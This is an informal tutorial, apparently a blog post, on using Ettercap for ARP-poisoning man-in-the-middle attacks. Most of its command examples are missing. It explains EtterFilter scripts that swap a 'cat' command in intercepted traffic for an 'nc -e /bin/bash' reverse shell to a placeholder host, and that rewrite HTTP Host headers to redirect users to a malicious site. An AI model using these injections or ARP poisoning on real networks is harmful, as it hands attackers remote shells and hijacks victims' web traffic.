# EtterCap

[![Logo](../../assets/7cfc948292fc.png)EtterFILTER & EtterCapMedium](https://medium.com/@shwajsophia/etterfilter-ettercap-162591fb091d)

In the world of github and google there is a plenty of different tools that can help you perform MITM attack or intercept network traffic. In this “article” (too hard to call it so) I will try and explain the EtterCap and it’s abilities.

![](../../assets/c7d6a5563087.png)

Soooo first of all let’s understand what it can be usefull for:

1 — Network traffic interception
2 — MITM attacks
3 — Packet manipulations and traffic filtering

We have two different versions, CLI or GUI.

While GUI may seem pretty easy, it’s not. I mean maybe, but idk…

![](../../assets/58e5b0deefcc.png)

First of all you have to run this, it will open the GUI. After that, choose “sniff” or “open”, up there on the top bar (you’ll see it when you just open the tool).

After configuring (setting eth1, wlan1 or whatever), press MITM, you’ll see plenty of options.

ARP poisoning — setting yourself as a man in the middle on the network. Without knowing, endpoints will transfer traffic through you, thinking that you’re the legit destination, you will capture the traffic and resend it to the real destination, for which you seem like the legit source.

(Comp A sends a message to Comp B, but between them YOU — a MITM MalComp. Comp A sees you as Comp B, because you tricked it (with a help of ARP, because it doesn’t check who is who really and if the response was legit, when looking for a MAC) and Comp B thinks you’re Comp A (because you also tricked him when he asked who is who with ARP).

![](../../assets/b22d7bd9c372.png)

I’m actually not that good in GUI so i’ll skip on that for now. Let’s get to CLI.

To run an ARP Spoofing (poisoning) attack we can use this command:

-T is for running in CLI
-i is to choose the interface
-M for MITM and arp is the type of MITM attack

In that situation, ettercap will attempt to poison the ARP cache of all hosts on the local network segment by broadcasting ARP replies.

That is also possible to specify a target for spoofing with next command:

Now when you have the traffic on the network and you can capture it, there’s some cooler topic and that is Packet Manipulation!!

It starts “simply” with understanding EtterFilter, which is an option in EtterCap (-F) that allows to manipulate, drop and detect odd trafic. So indeed that’s also useful for Blue teems, because it can find and drop suspicious packets.

So we’ll begin with understanding how it works…
EtterCap comes with -F filter option, which allows to use EtterFilter.ef files. Those files are compiled from .ecf files (source filter files). Those files are written in a language that is similar to C language.

This is an example of a source filter file. Let’s break it so we can understand better how to build those:

ip.proto == TCP : Checks if the packet is TCP.
search (DATA.data, “cat”) : Looks for "cat" in the packet data.
replace(“cat”, “nc -e /bin/bash x.x.x.x 6666”) : Replaces "cat" with a reverse shell command.

Basically just like that we created a command that allowed us, as a MITM, capture a packet, from some computer on a network that ran a command “cat” on another server/computer. When we got the packet, we taught it to replace the regular command into a reverse shell line, so whenever a user runs “cat” again, they are basically open the reverse shell, amazing isn’t it?

Another example:

This one is pretty cool:

ip.proto == TCP && tcp.dst == 80 : Checks if the packet is TCP and if there is port 80.
search(DATA.data, “Host: “) : Looks for host in a packet.
replace(“Host: “, “Host: maliciouswebsite.com\r\n”) : Replaces the legit host with malicious website, which makes it an HTTP redirect attack.
Now you will probably understand the other lines, but i want to explain this one:

If a GET request is found, this line replaces it with an “HTTP 301 Moved Permanently response”. This response tells the client, that the requested resource has been permanently moved to a new URL, which in this case is our malicious website.

How to compile?

How to run?

- T : CLI mode.
  -i eth0 : Specify the network interface.
  -M arp:remote : Perform ARP poisoning on the target and gateway.
  /target\_ip/ /gateway\_ip/ : Specify the target IP and gateway IP.
  -F redirect\_http.ef : Use the compiled filter file.
